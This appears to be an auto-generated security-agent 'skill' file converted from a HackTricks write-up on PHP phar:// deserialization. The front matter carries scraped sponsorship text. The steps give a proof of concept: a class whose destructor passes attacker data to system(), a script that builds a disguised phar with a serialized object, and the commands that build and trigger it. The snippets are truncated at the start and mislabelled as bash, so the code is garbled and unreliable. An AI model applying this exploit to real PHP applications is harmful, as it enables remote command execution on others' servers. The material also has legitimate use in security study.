---
id: challenge-phar-deserialization-ef37df
name: phar:// deserialization
description: {% embed url="https://blog.ripstech.com/2018/new-php-exploitation-technique/" %} Bug bounty tip: sign up for Intigriti, a premium bug bounty platform created by hackers, for hackers! Join us at https://go.intigriti.com/hacktricks today, and start earning bounties up to $100,000! {% embed url="https://go.intigriti.com/hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTric
category: web
triggers: [phar deserialization, path_traversal, unknown, phar, deserialization]
tools: [file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-fd8b748eeb70
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# phar:// deserialization

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-fd8b748eeb70.json` (`TECH-6F6FBC2F6E267E5D`)
**Source validation:** `imported`

## When to use

- phar:// deserialization
- path_traversal
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
data = $data;
	}
	
	function __destruct() {
		system($this->data);
	}
}

filesize("phar://test.phar"); #The attacker can control this path
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
data = $data;
	}
	
	function __destruct() {
		system($this->data);
	}
}

// create new Phar
$phar = new Phar('test.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');
$phar->setStub("\xff\xd8\xff\n");

// add object of any class as meta data
$object = new AnyClass('whoami');
$phar->setMetadata($object);
$phar->stopBuffering();
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
php --define phar.readonly=0 create_phar.php
```

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
php vuln.php
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
